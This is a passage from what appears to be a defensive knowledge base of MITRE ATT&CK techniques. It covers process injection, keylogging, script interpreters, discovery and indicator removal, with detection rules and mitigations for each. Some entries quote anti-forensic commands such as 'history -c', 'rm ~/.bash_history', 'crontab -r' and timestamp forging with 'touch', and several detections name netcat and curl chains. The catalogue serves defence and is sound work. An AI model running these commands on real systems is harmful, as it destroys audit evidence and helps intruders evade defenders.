Adversaries may inject malicious code into a process via process doppelgänging in order to evade process-based defenses as well as possibly elevate privileges. Process doppelgänging is a method of executing arbitrary code in the address space of a separate live process.
Windows Transactional NTFS (TxF) was introduced in Vista as a method to perform safe file operations. To ensure data integrity, TxF enables only one transacted handle to write to a file at a given time. Until the write handle transaction is terminated, all other handles are isolated from the writer and may only read the committed version of the file that existed at the time the handle was opened. To avoid corruption, TxF performs an automatic rollback if the system or application fails during a write transaction.
Although deprecated, the TxF application programming interface (API) is still enabled as of Windows 10.
Detect: Detects adversary abuse of Transactional NTFS (TxF) and undocumented process loading mechanisms (e.g., NtCreateProcessEx) to create a hollowed process from an uncommitted, maliciously tainted file image in memory, later executed via NtCreateThreadEx.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/013

## T1055.014: Process Injection: VDSO Hijacking
names: t1055.014; vdso hijacking
Tactic: stealth, privilege escalation
Adversaries may inject malicious code into processes via VDSO hijacking in order to evade process-based defenses as well as possibly elevate privileges. Virtual dynamic shared object (vdso) hijacking is a method of executing arbitrary code in the address space of a separate live process.
VDSO hijacking involves redirecting calls to dynamically linked shared libraries. Memory protections may prevent writing executable code to a process via Ptrace System Calls. However, an adversary may hijack the syscall interface code stubs mapped into a process from the vdso shared object to execute syscalls to open and map a malicious shared object. This code can then be invoked by redirecting the execution flow of the process via patched memory address references stored in a process' global offset table (which stores absolute addresses of mapped library functions).
Detect: Detects the redirection of syscall execution flow via modification of VDSO code stubs or GOT entries to load and execute a malicious shared object through mmap and ptrace.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/014

## T1055.015: Process Injection: ListPlanting
names: t1055.015
Tactic: stealth, privilege escalation
Adversaries may abuse list-view controls to inject malicious code into hijacked processes in order to evade process-based defenses as well as possibly elevate privileges. ListPlanting is a method of executing arbitrary code in the address space of a separate live process. Code executed via ListPlanting may also evade detection from security products since the execution is masked under a legitimate process.
List-view controls are user interface windows used to display collections of items. Information about an application's list-view settings is stored within the process' memory in a SysListView32 control.
Detect: Detects the use of message-based injection by monitoring for sequences involving FindWindow (EnumWindows or EnumChildWindows), VirtualAllocEx or related API calls, combined with suspicious PostMessage/SendMessage (e.g., LVM_SETITEMPOSITION) use to SysListView32 controls, followed by LVM_SORTITEMS invocation instead of WriteProcessMemory.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of process injection based on common sequences of behavior that occur during the injection process.
Read more: https://attack.mitre.org/techniques/T1055/015

## T1056: Input Capture
names: t1056; input capture
Tactic: collection, credential access
Adversaries may use methods of capturing user input to obtain credentials or collect information. During normal system usage, users often provide credentials to various different locations, such as login pages/portals or system dialog boxes. Input capture mechanisms may be transparent to the user (e.g. Credential API Hooking) or rely on deceiving the user into providing input into what they believe to be a genuine service (e.g. Web Portal Capture).
Detect: Detects use of tools/scripts accessing input devices like /dev/input/* or evdev via suspicious processes lacking GUI context.
Read more: https://attack.mitre.org/techniques/T1056

## T1056.001: Input Capture: Keylogging
names: t1056.001; keylogging; keylogger
Tactic: collection, credential access
Adversaries may log user keystrokes to intercept credentials as the user types them. Keylogging is likely to be used to acquire credentials for new access opportunities when OS Credential Dumping efforts are not effective, and may require an adversary to intercept keystrokes on a system for a substantial period of time before credentials can be successfully captured. In order to increase the likelihood of capturing credentials quickly, an adversary may also perform actions such as clearing browser cookies to force users to reauthenticate to systems.
Keylogging is the most prevalent type of input capture, with many different ways of intercepting keystrokes. Some methods include:
* Hooking API callbacks used for processing keystrokes. Unlike Credential API Hooking, this focuses solely on API functions intended for processing keystroke data.
Detect: Detects non-system processes accessing /dev/input/* or issuing ptrace/evdev syscalls used for reading keystroke buffers directly.
Read more: https://attack.mitre.org/techniques/T1056/001

## T1056.002: Input Capture: GUI Input Capture
names: t1056.002; gui input capture
Tactic: collection, credential access
Adversaries may mimic common operating system GUI components to prompt users for credentials with a seemingly legitimate prompt. When programs are executed that need additional privileges than are present in the current user context, it is common for the operating system to prompt the user for proper credentials to authorize the elevated privileges for the task (ex: Bypass User Account Control).
Detect: Detects GUI-based credential prompts invoked via zenity/kdialog/dialog or X11 APIs from non-user-facing scripts or background shell sessions, often with authentication-related text.
Prevent:
- User Training: Use user training as a way to bring awareness and raise suspicion for potentially malicious events and dialog boxes (ex: Office documents prompting for credentials).
Read more: https://attack.mitre.org/techniques/T1056/002

## T1056.003: Input Capture: Web Portal Capture
names: t1056.003; web portal capture
Tactic: collection, credential access
Adversaries may install code on externally facing portals, such as a VPN login page, to capture and transmit credentials of users who attempt to log into the service. For example, a compromised login page may log provided user credentials before logging the user in to the service.
This variation on input capture may be conducted post-compromise using legitimate administrative access as a backup measure to maintain network access through External Remote Services and Valid Accounts or as part of the initial compromise by exploitation of the externally facing web service.
Detect: Detects unauthorized modifications to login-facing web server files (e.g., index.php, login.js) typically tied to VPN, SSO, or intranet portals.
Prevent:
- Privileged Account Management: Do not allow administrator accounts that have permissions to modify the Web content of organization login portals to be used for day-to-day operations that may expose them to potential adversaries on unprivileged systems.
Read more: https://attack.mitre.org/techniques/T1056/003

## T1056.004: Input Capture: Credential API Hooking
names: t1056.004; credential api hooking
Tactic: collection, credential access
Adversaries may hook into Windows application programming interface (API) functions and Linux system functions to collect user credentials. Malicious hooking mechanisms may capture API or function calls that include parameters that reveal user authentication credentials. Unlike Keylogging, this technique focuses specifically on API functions that include parameters that reveal user credentials.
In Windows, hooking involves redirecting calls to these functions and can be implemented via:
* **Hooks procedures**, which intercept and execute designated code in response to events such as messages, keystrokes, and mouse inputs.
* **Import address table (IAT) hooking**, which use modifications to a process’s IAT, where pointers to imported API functions are stored.
* **Inline hooking**, which overwrites the first bytes in an API function to redirect code flow.
Detect: Detects credential interception via malicious LD_PRELOAD-based shared libraries loaded into ssh, sudo, or scp processes.
Read more: https://attack.mitre.org/techniques/T1056/004

## T1057: Process Discovery
names: t1057; process discovery
Tactic: discovery
Adversaries may attempt to get information about running processes on a system. Information obtained could be used to gain an understanding of common software/applications running on systems within the network. Administrator or otherwise elevated access may provide better process details. Adversaries may use the information from Process Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detect: Detects execution of common process enumeration utilities (e.g., ps, top, htop) or access to /proc with suspicious ancestry.
Read more: https://attack.mitre.org/techniques/T1057

## T1059: Command and Scripting Interpreter
names: t1059; command and scripting interpreter
Tactic: execution
Adversaries may abuse command and script interpreters to execute commands, scripts, or binaries. These interfaces and languages provide ways of interacting with computer systems and are a common feature across many different platforms. Most systems come with some built-in command-line interface and scripting capabilities, for example, macOS and Linux distributions include some flavor of Unix Shell while Windows installations include the Windows Command Shell and PowerShell.
There are also cross-platform interpreters such as Python, as well as those commonly associated with client applications such as JavaScript and Visual Basic.
Detect: Detects use of shell interpreters (e.g., bash, sh, python, perl) initiated by users or processes not normally executing them, especially when chaining suspicious utilities like netcat, curl, or ssh.
Prevent:
- Limit Software Installation: Prevent user installation of unrequired command and scripting interpreters.
- Code Signing: Where possible, only permit execution of signed scripts.
- Disable or Remove Feature or Program: Disable or remove any unnecessary or unused shells or interpreters.
- Execution Prevention: Use application control where appropriate.
Read more: https://attack.mitre.org/techniques/T1059

## T1059.001: Command and Scripting Interpreter: PowerShell
names: t1059.001
Tactic: execution
Adversaries may abuse PowerShell commands and scripts for execution. PowerShell is a powerful interactive command-line interface and scripting environment included in the Windows operating system. PowerShell can also be installed on Linux and macOS. Adversaries can use PowerShell to perform a number of actions, including discovery of information and execution of code. Examples include the Start-Process cmdlet which can be used to run an executable and the Invoke-Command cmdlet which runs a command locally or on a remote computer (though administrator permissions are required to use PowerShell to connect to remote systems).
PowerShell may also be used to download and run executables from the Internet, which can be executed from disk or in memory without touching disk.
A number of PowerShell-based offensive testing tools are available, including Empire, PowerSploit, PoshC2, and PSAttack.
Detect: Detects behavioral chains where PowerShell is launched with encoded commands, unusual parent processes, or suspicious modules loaded, potentially followed by network connections or child process spawning.
Prevent:
- Disable or Remove Feature or Program: It may be possible to remove PowerShell from systems when not needed, but a review should be performed to assess the impact to an environment, since it could be in use for many legitimate purposes and administrative functions.
- Antivirus/Antimalware: Anti-virus can be used to automatically quarantine suspicious files.
- Code Signing: Set PowerShell execution policy to execute only signed scripts.
- Privileged Account Management: When PowerShell is necessary, consider restricting PowerShell execution policy to administrators.
Read more: https://attack.mitre.org/techniques/T1059/001

## T1059.002: Command and Scripting Interpreter: AppleScript
names: t1059.002
Tactic: execution
Adversaries may abuse AppleScript for execution. AppleScript is a macOS scripting language designed to control applications and parts of the OS via inter-application messages called AppleEvents. These AppleEvent messages can be sent independently or easily scripted with AppleScript. These events can locate open windows, send keystrokes, and interact with almost any open application locally or remotely.
Scripts can be run from the command-line via osascript /path/to/script or osascript -e "script here". Aside from the command line, scripts can be executed in numerous ways including Mail rules, Calendar.app alarms, and Automator workflows. AppleScripts can also be executed as plain text shell scripts by adding #!/usr/bin/osascript to the start of the script file.
Detect: Detects AppleScript execution via 'osascript', NSAppleScript/OSAScript APIs, and abnormal application control events across user sessions.
Prevent:
- Code Signing: Require that all AppleScript be signed by a trusted developer ID before being executed - this will prevent random AppleScript code from executing.
- Execution Prevention: Use application control where appropriate.
Read more: https://attack.mitre.org/techniques/T1059/002

## T1059.003: Command and Scripting Interpreter: Windows Command Shell
names: t1059.003; windows command shell
Tactic: execution
Adversaries may abuse the Windows command shell for execution. The Windows command shell (cmd) is the primary command prompt on Windows systems. The Windows command prompt can be used to control almost any aspect of a system, with various permission levels required for different subsets of commands. The command prompt can be invoked remotely via Remote Services such as SSH.
Batch files (ex: .bat or .cmd) also provide the shell with a list of sequential commands to run, as well as normal scripting operations such as conditionals and loops. Common uses of batch files include long or repetitive tasks, or the need to run the same set of commands on multiple systems.
Adversaries may leverage cmd to execute various commands and payloads. Common uses include cmd to execute a single command, or abusing cmd interactively with input and output forwarded over a command and control channel.
Detect: Detects interactive or scripted abuse of cmd.exe, batch files, or shell invocation chains.
Prevent:
- Execution Prevention: Use application control where appropriate.
Read more: https://attack.mitre.org/techniques/T1059/003

## T1059.004: Command and Scripting Interpreter: Unix Shell
names: t1059.004; unix shell
Tactic: execution
Adversaries may abuse Unix shell commands and scripts for execution. Unix shells are the primary command prompt on Linux, macOS, and ESXi systems, though many variations of the Unix shell exist (e.g. sh, ash, bash, zsh, etc.) depending on the specific OS or distribution. Unix shells can control every aspect of a system, with certain commands requiring elevated privileges.
Unix shells also support scripts that enable sequential execution of commands as well as other typical programming operations such as conditionals and loops. Common uses of shell scripts include long or repetitive tasks, or the need to run the same set of commands on multiple systems.
Detect: Detects bash, sh, zsh, or BusyBox shell execution initiated via remote sessions, unauthorized users, or embedded within secondary script interpreters.
Prevent:
- Execution Prevention: Use application control where appropriate.
Read more: https://attack.mitre.org/techniques/T1059/004

## T1059.005: Command and Scripting Interpreter: Visual Basic
names: t1059.005; visual basic
Tactic: execution
Adversaries may abuse Visual Basic (VB) for execution. VB is a programming language created by Microsoft with interoperability with many Windows technologies such as Component Object Model and the Native API through the Windows API. Although tagged as legacy with no planned future evolutions, VB is integrated and supported in the .NET Framework and cross-platform .NET Core.
Detect: Detects abuse of Mono/.NET Core environments to execute VB-like scripts, often in environments with Office emulation or WINE.
Prevent:
- Disable or Remove Feature or Program: Turn off or restrict access to unneeded VB components.
- Antivirus/Antimalware: Anti-virus can be used to automatically quarantine suspicious files.
- Execution Prevention: Use application control where appropriate.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent Visual Basic scripts from executing potentially malicious downloaded content.
Read more: https://attack.mitre.org/techniques/T1059/005

## T1059.006: Command and Scripting Interpreter: Python
names: t1059.006
Tactic: execution
Adversaries may abuse Python commands and scripts for execution. Python is a very popular scripting/programming language, with capabilities to perform many functions. Python can be executed interactively from the command-line (via the python.exe interpreter) or via scripts (.py) that can be written and distributed to different systems. Python code can also be compiled into binary executables.
Python comes with many built-in packages to interact with the underlying system, such as file operations and device I/O. Adversaries can use these libraries to download and execute commands or other scripts as well as perform various malicious behaviors.
Detect: Detects Python execution from non-standard user contexts or cron jobs that invoke outbound traffic, access sensitive files, or perform process injection (e.g., ptrace or /proc memory maps).
Prevent:
- Audit: Inventory systems for unauthorized Python installations.
- Antivirus/Antimalware: Anti-virus can be used to automatically quarantine suspicious files.
- Limit Software Installation: Prevent users from installing Python where not required.
- Execution Prevention: Denylist Python where not required.
Read more: https://attack.mitre.org/techniques/T1059/006

## T1059.007: Command and Scripting Interpreter: JavaScript
names: t1059.007
Tactic: execution
Adversaries may abuse various implementations of JavaScript for execution. JavaScript (JS) is a platform-independent scripting language (compiled just-in-time at runtime) commonly associated with scripts in webpages, though JS can be executed in runtime environments outside the browser.
JScript is the Microsoft implementation of the same scripting standard. JScript is interpreted via the Windows Script engine and thus integrated with many components of Windows such as the Component Object Model and Internet Explorer HTML Application (HTA) pages.
Detect: Detects Node.js or JavaScript interpreter execution from web shells, cron jobs, or local users.
Prevent:
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to prevent JavaScript scripts from executing potentially malicious downloaded content.
- Execution Prevention: Denylist scripting where appropriate.
- Disable or Remove Feature or Program: Turn off or restrict access to unneeded scripting components.
- Restrict Web-Based Content: Script blocking extensions can help prevent the execution of JavaScript and HTA files that may commonly be used during the exploitation process.
Read more: https://attack.mitre.org/techniques/T1059/007

## T1059.008: Command and Scripting Interpreter: Network Device CLI
names: t1059.008; network device cli
Tactic: execution
Adversaries may abuse scripting or built-in command line interpreters (CLI) on network devices to execute malicious command and payloads. The CLI is the primary means through which users and administrators interact with the device in order to view system information, modify device operations, or perform diagnostic and administrative functions. CLIs typically contain various permission levels required for different commands.
Scripting interpreters automate tasks and extend functionality beyond the command set included in the network OS. The CLI and scripting interpreter are accessible through a direct console connection, or through remote means, such as telnet or SSH.
Detect: Detects unauthorized or anomalous use of command-line interfaces (CLI) on network devices.
Prevent:
- Execution Prevention: TACACS+ can keep control over which commands administrators are permitted to use through the configuration of authentication and command authorization.
- Privileged Account Management: Use of Authentication, Authorization, and Accounting (AAA) systems will limit actions administrators can perform and provide a history of user actions to detect unauthorized use and abuse.
- User Account Management: Use of Authentication, Authorization, and Accounting (AAA) systems will limit actions users can perform and provide a history of user actions to detect unauthorized use and abuse.
Read more: https://attack.mitre.org/techniques/T1059/008

## T1059.009: Command and Scripting Interpreter: Cloud API
names: t1059.009; cloud api
Tactic: execution
Adversaries may abuse cloud APIs to execute malicious commands. APIs available in cloud environments provide various functionalities and are a feature-rich method for programmatic access to nearly all aspects of a tenant. These APIs may be utilized through various methods such as command line interpreters (CLIs), in-browser Cloud Shells, PowerShell modules like Azure for PowerShell, or software developer kits (SDKs) available for languages such as Python.
Cloud API functionality may allow for administrative access across all major services in a tenant such as compute, storage, identity and access management (IAM), networking, and security policies.
Detect: Detects adversarial use of cloud APIs for command execution, resource control, or reconnaissance.
Prevent:
- Execution Prevention: Use application control where appropriate to block use of PowerShell CmdLets or other host based resources to access cloud API resources.
- Privileged Account Management: Use of proper Identity and Access Management (IAM) with Role Based Access Control (RBAC) policies to limit actions administrators can perform and provide a history of administrative actions to detect unauthorized use and abuse.
Read more: https://attack.mitre.org/techniques/T1059/009

## T1059.010: Command and Scripting Interpreter: AutoHotKey & AutoIT
names: t1059.010; autohotkey & autoit
Tactic: execution
Adversaries may execute commands and perform malicious tasks using AutoIT and AutoHotKey automation scripts. AutoIT and AutoHotkey (AHK) are scripting languages that enable users to automate Windows tasks. These automation scripts can be used to perform a wide variety of actions, such as clicking on buttons, entering text, and opening and closing programs.
Adversaries may use AHK (.ahk) and AutoIT (.au3) scripts to execute malicious code on a victim's system. For example, adversaries have used for AHK to execute payloads and other modular malware such as keyloggers. Adversaries have also used custom AHK files containing embedded malware as Phishing payloads.
These scripts may also be compiled into self-contained executable payloads (.exe).
Detect: Detects execution of AutoHotKey or AutoIT interpreters or compiled scripts used for unauthorized automation, command execution, or payload delivery, correlated with anomalous process lineage, command-line arguments, or script creation events.
Prevent:
- Execution Prevention: Use application control to prevent execution of AutoIt3.exe, AutoHotkey.exe, and other related features that may not be required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1059/010

## T1059.011: Command and Scripting Interpreter: Lua
names: t1059.011
Tactic: execution
Adversaries may abuse Lua commands and scripts for execution. Lua is a cross-platform scripting and programming language primarily designed for embedded use in applications. Lua can be executed on the command-line (through the stand-alone lua interpreter), via scripts (.lua), or from Lua-embedded programs (through the struct lua_State).
Lua scripts may be executed by adversaries for malicious purposes. Adversaries may incorporate, abuse, or replace existing Lua interpreters to allow for malicious Lua command execution at runtime.
Detect: Detects invocation of lua or luajit interpreters by users or services outside of expected packages, chained with script drop or memory artifacts.
Prevent:
- Limit Software Installation: Prevent users from installing Lua where not required.
- Audit: Inventory systems for unauthorized Lua installations.
- Execution Prevention: Denylist Lua interpreters where appropriate.
Read more: https://attack.mitre.org/techniques/T1059/011

## T1059.012: Command and Scripting Interpreter: Hypervisor CLI
names: t1059.012; hypervisor cli
Tactic: execution
Adversaries may abuse hypervisor command line interpreters (CLIs) to execute malicious commands. Hypervisor CLIs typically enable a wide variety of functionality for managing both the hypervisor itself and the guest virtual machines it hosts.
For example, on ESXi systems, tools such as esxcli and vim-cmd allow administrators to configure firewall rules and log forwarding on the hypervisor, list virtual machines, start and stop virtual machines, and more. Adversaries may be able to leverage these tools in order to support further actions, such as File and Directory Discovery or Data Encrypted for Impact.
Detect: Detects suspicious use of ESXi native CLI tools like esxcli and vim-cmd by unauthorized users or outside expected maintenance windows.
Read more: https://attack.mitre.org/techniques/T1059/012

## T1059.013: Command and Scripting Interpreter: Container CLI/API
names: t1059.013; container cli/api
Tactic: execution
Adversaries may abuse built-in CLI tools or API calls to execute malicious commands in containerized environments.
The Docker CLI is used for managing containers via an exposed API point from the dockerd daemon. Some common examples of Docker CLI include Docker Desktop CLI and Docker Compose, but users are also able to use SDKs to interact with the API. For example, Docker SDK for Python can be used to run commands within a Python application.
Detect: Execution of container orchestration commands (e.g., docker exec, kubectl exec) or API-driven interactions with running containers from unauthorized hosts or non-standard user contexts.
Prevent:
- Privileged Account Management: Restrict permissions on API access.
- Execution Prevention: Deny scripting where appropriate.
Read more: https://attack.mitre.org/techniques/T1059/013

## T1068: Exploitation for Privilege Escalation
names: t1068; exploitation for privilege escalation
Tactic: privilege escalation
Adversaries may exploit software vulnerabilities in an attempt to elevate privileges. Exploitation of a software vulnerability occurs when an adversary takes advantage of a programming error in a program, service, or within the operating system software or kernel itself to execute adversary-controlled code. Security constructs such as permission levels will often hinder access to information and use of certain techniques, so adversaries will likely need to perform privilege escalation to include use of software exploitation to circumvent those restrictions.
Detect: Detects escalation via vulnerable setuid binaries or kernel modules, often chained with unusual access to /proc/kallsyms or /dev/kmem.
Prevent:
- Update Software: Update software regularly by employing patch management for internal enterprise endpoints and servers.
- Exploit Protection: Security applications that look for behavior used during exploitation such as Windows Defender Exploit Guard (WDEG) and the Enhanced Mitigation Experience Toolkit (EMET) can be used to mitigate some exploitation behavior.
- Application Isolation and Sandboxing: Make it difficult for adversaries to advance their operation through exploitation of undiscovered or unpatched vulnerabilities by using sandboxing.
- Threat Intelligence Program: Develop a robust cyber threat intelligence capability to determine what types and levels of threat may use software exploits and 0-days against a particular organization.
Read more: https://attack.mitre.org/techniques/T1068

## T1069: Permission Groups Discovery
names: t1069; permission groups discovery
Tactic: discovery
Adversaries may attempt to discover group and permission settings. This information can help adversaries determine which user accounts and groups are available, the membership of users in particular groups, and which users and groups have elevated permissions.
Adversaries may attempt to discover group permission settings in many different ways. This data may provide the adversary with information about the compromised environment that can be used in follow-on activity and targeting.
Detect: Detection of group enumeration using commands like 'id', 'groups', or 'getent group', often followed by privilege escalation or SSH lateral movement.
Read more: https://attack.mitre.org/techniques/T1069

## T1069.001: Permission Groups Discovery: Local Groups
names: t1069.001; local groups
Tactic: discovery
Adversaries may attempt to find local system groups and permission settings. The knowledge of local system permission groups can help adversaries determine which groups exist and which users belong to a particular group. Adversaries may use this information to determine which users have elevated permissions, such as the users found within the local administrators group.
Commands such as net localgroup of the Net utility, dscl. -list /Groups on macOS, and groups on Linux can list local groups.
Detect: Detects enumeration of local groups using common binaries (groups, getent, cat /etc/group) or scripting with suspicious lineage.
Read more: https://attack.mitre.org/techniques/T1069/001

## T1069.002: Permission Groups Discovery: Domain Groups
names: t1069.002; domain groups
Tactic: discovery
Adversaries may attempt to find domain-level groups and permission settings. The knowledge of domain-level permission groups can help adversaries determine which groups exist and which users belong to a particular group. Adversaries may use this information to determine which users have elevated permissions, such as domain administrators.
Commands such as net group /domain of the Net utility, dscacheutil -q group on macOS, and ldapsearch on Linux can list domain-level groups.
Detect: Behavioral detection of domain group enumeration via ldapsearch or custom scripts leveraging LDAP over the network.
Read more: https://attack.mitre.org/techniques/T1069/002

## T1069.003: Permission Groups Discovery: Cloud Groups
names: t1069.003; cloud groups
Tactic: discovery
Adversaries may attempt to find cloud groups and permission settings. The knowledge of cloud permission groups can help adversaries determine the particular roles of users and groups within an environment, as well as which users are associated with a particular group.
With authenticated access there are several tools that can be used to find permissions groups. The Get-MsolRole PowerShell cmdlet can be used to obtain roles and permissions groups for Exchange and Office 365 accounts.
Detect: Detects adversarial use of cloud-native APIs (e.g., AWS IAM, Azure RBAC, GCP Identity) to enumerate cloud group memberships or policy mappings via unauthorized sessions or scripts.
Read more: https://attack.mitre.org/techniques/T1069/003

## T1070: Indicator Removal
names: t1070; indicator removal
Tactic: stealth
Adversaries may selectively delete or modify artifacts generated to reduce indications of their presence and blend in with legitimate activity. Rather than broadly removing evidence, adversaries may target specific artifacts that appear anomalous or are likely to draw scrutiny, while leaving sufficient data intact to maintain the appearance of normal system behavior.
Artifacts such as command histories, log entries, or file metadata may be altered in ways that align with expected user or system activity. Location, format, and type of artifact (such as command or login history) are often platform-specific, allowing adversaries to tailor modifications that minimize suspicion.
Detect: Detects deletion or overwriting of bash history, syslog, audit logs, and .ssh metadata following privilege elevation or suspicious process spawning.
Prevent:
- Encrypt Sensitive Information: Obfuscate/encrypt event files locally and in transit to avoid giving feedback to an adversary.
- Remote Data Storage: Automatically forward events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
- Restrict File and Directory Permissions: Protect generated event files that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
Read more: https://attack.mitre.org/techniques/T1070

## T1070.003: Indicator Removal: Clear Command History
names: t1070.003; clear command history
Tactic: stealth
In addition to clearing system logs, an adversary may clear the command history of a compromised account to conceal the actions undertaken during an intrusion. Various command interpreters keep track of the commands users type in their terminal so that users can retrace what they've done.
On Linux and macOS, these command histories can be accessed in a few different ways. While logged in, this command history is tracked in a file pointed to by the environment variable HISTFILE. When a user logs off a system, this information is flushed to a file in the user's home directory called ~/.bash_history. The benefit of this is that it allows users to go back to commands they've used before in different sessions. Adversaries may delete their commands from these logs by manually clearing the history (history -c) or deleting the bash history file rm ~/.bash_history.
Detect: Detects adversary behavior clearing command history via history -c, deletion or modification of ~/.bash_history, or manipulation of the HISTFILE environment variable post-login.
Prevent:
- Remote Data Storage: Forward logging of historical data to remote data store and centralized logging solution to preserve historical command line log data.
- Restrict File and Directory Permissions: Preventing users from deleting or writing to certain files can stop adversaries from maliciously altering their ~/.bash_history or ConsoleHost_history.txt files.
- Environment Variable Permissions: Making the environment variables associated with command history read only may ensure that the history is preserved.
Read more: https://attack.mitre.org/techniques/T1070/003

## T1070.004: Indicator Removal: File Deletion
names: t1070.004; file deletion
Tactic: stealth
Adversaries may delete files left behind by the actions of their intrusion activity. Malware, tools, or other non-native files dropped or created on a system by an adversary (ex: Ingress Tool Transfer) may leave traces to indicate to what was done within a network and how. Removal of these files can occur during an intrusion, or as part of a post-intrusion process to minimize the adversary's footprint.
There are tools available from the host operating system to perform cleanup, but adversaries may use other tools as well. Examples of built-in Command and Scripting Interpreter functions include del on Windows, rm or unlink on Linux and macOS, and rm on ESXi.
Detect: Detects deletion of suspicious files (e.g., payloads, temp exes, scripts) via rm, unlink, or secure deletion tools like shred, especially when performed by unexpected users or shortly after execution.
Read more: https://attack.mitre.org/techniques/T1070/004

## T1070.005: Indicator Removal: Network Share Connection Removal
names: t1070.005; network share connection removal
Tactic: stealth
Adversaries may remove share connections that are no longer useful in order to clean up traces of their operation. Windows shared drive and SMB/Windows Admin Shares connections can be removed when no longer needed. Net is an example utility that can be used to remove network share connections with the net use \\system\share /delete command.
Detect: Detects network share disconnection attempts using command-line tools like net use /delete, PowerShell Remove-SmbMapping, and correlation with process lineage and SMB session teardown activity.
Read more: https://attack.mitre.org/techniques/T1070/005

## T1070.006: Indicator Removal: Timestomp
names: t1070.006; timestomp
Tactic: stealth
Adversaries may modify file time attributes to hide new files or changes to existing files. Timestomping is a technique that modifies the timestamps of a file (the modify, access, create, and change times), often to mimic files that are in the same folder and blend malicious files with legitimate files.
In Windows systems, both the $STANDARD_INFORMATION ($SI) and $FILE_NAME ($FN) attributes record times in a Master File Table (MFT) file. $SI (dates/time stamps) is displayed to the end user, including in the File System view, while $FN is dealt with by the kernel.
Modifying the $SI attribute is the most common method of timestomping because it can be modified at the user level using API calls. $FN timestomping, however, typically requires interacting with the system kernel or moving or renaming a file.
Detect: Detects use of timestamp-altering commands like touch -a -m -t or touch -r, particularly when executed by unusual users or in suspicious directories.
Read more: https://attack.mitre.org/techniques/T1070/006

## T1070.007: Indicator Removal: Clear Network Connection History and Configurations
names: t1070.007; clear network connection history and configurations
Tactic: stealth
Adversaries may clear or remove evidence of malicious network connections in order to clean up traces of their operations. Configuration settings as well as various artifacts that highlight connection history may be created on a system and/or in application logs from behaviors that require network connections, such as Remote Services or External Remote Services. Defenders may use these artifacts to monitor or otherwise analyze network connections created by adversaries.
Network connection history may be stored in various locations. For example, RDP connection history may be stored in Windows Registry values under:
* HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Default
* HKEY_CURRENT_USER\Software\Microsoft\Terminal Server Client\Servers
Detect: Detects deletion or overwriting of logs/configs that store SSH or proxy activity, such as /var/log/auth.log or custom .bash_history clearing tied to SSH sessions or firewall rule changes.
Prevent:
- Remote Data Storage: Automatically forward events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
- Restrict Registry Permissions: Protect generated event files and logs that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
Read more: https://attack.mitre.org/techniques/T1070/007

## T1070.008: Indicator Removal: Clear Mailbox Data
names: t1070.008; clear mailbox data
Tactic: stealth
Adversaries may modify mail and mail application data to remove evidence of their activity. Email applications allow users and other programs to export and delete mailbox data via command line tools or use of APIs. Mail application data can be emails, email metadata, or logs generated by the application or operating system, such as export requests.
Detect: Detects the use of mail utilities like mail or mailx to delete mailbox content, or file-level deletion of inbox files from /var/spool/mail/ or /var/mail/ following suspicious sessions.
Prevent:
- Restrict File and Directory Permissions: Protect generated event files that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
- Audit: In an Exchange environment, Administrators can use Get-TransportRule / Remove-TransportRule to discover and remove potentially malicious transport rules.
- Remote Data Storage: Automatically forward mail data and events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
Read more: https://attack.mitre.org/techniques/T1070/008

## T1070.009: Indicator Removal: Clear Persistence
names: t1070.009; clear persistence
Tactic: stealth
Adversaries may clear artifacts associated with previously established persistence on a host system to remove evidence of their activity. This may involve various actions, such as removing services, deleting executables, Modify Registry, Plist File Modification, or other methods of cleanup to prevent defenders from collecting evidence of their persistent presence. Adversaries may also delete accounts previously created to maintain persistence (i.e. Create Account).
In some instances, artifacts of persistence may also be removed once an adversary’s persistence is executed in order to prevent errors with the new instance of the malware.
Detect: Detects removal of persistence artifacts such as crontab entries, systemd service units, and malicious user accounts through commands like crontab -r, rm /etc/systemd/system/*.service, or userdel.
Prevent:
- Restrict File and Directory Permissions: Protect generated event files that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
- Remote Data Storage: Automatically forward events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
Read more: https://attack.mitre.org/techniques/T1070/009

## T1070.010: Indicator Removal: Relocate Malware
names: t1070.010; relocate malware
Tactic: stealth
Once a payload is delivered, adversaries may reproduce copies of the same malware on the victim system to remove evidence of their presence and/or avoid defenses. Copying malware payloads to new locations may also be combined with File Deletion to cleanup older artifacts.
Relocating malware may be a part of many actions intended to evade defenses. For example, adversaries may copy and rename payloads to better blend into the local environment (i.e., Match Legitimate Resource Name or Location). Payloads may also be repositioned to target File/Path Exclusions as well as specific locations associated with establishing Persistence.
Detect: Detects binary movement or copying between untrusted and trusted paths (e.g., /tmp/ → /usr/bin/ or /etc/init.d/) that may indicate persistence attempts or cleanup of origin traces.
Read more: https://attack.mitre.org/techniques/T1070/010

## T1071: Application Layer Protocol
names: t1071; application layer protocol
Tactic: command and control
Adversaries may communicate using OSI application layer protocols to avoid detection/network filtering by blending in with existing traffic. Commands to the remote system, and often the results of those commands, will be embedded within the protocol traffic between the client and server.
Adversaries may utilize many different protocols, including those used for web browsing, transferring files, electronic mail, DNS, or publishing/subscribing. For connections that occur internally within an enclave (such as those between a proxy or pivot node and other nodes), commonly used protocols are SMB, SSH, or RDP.
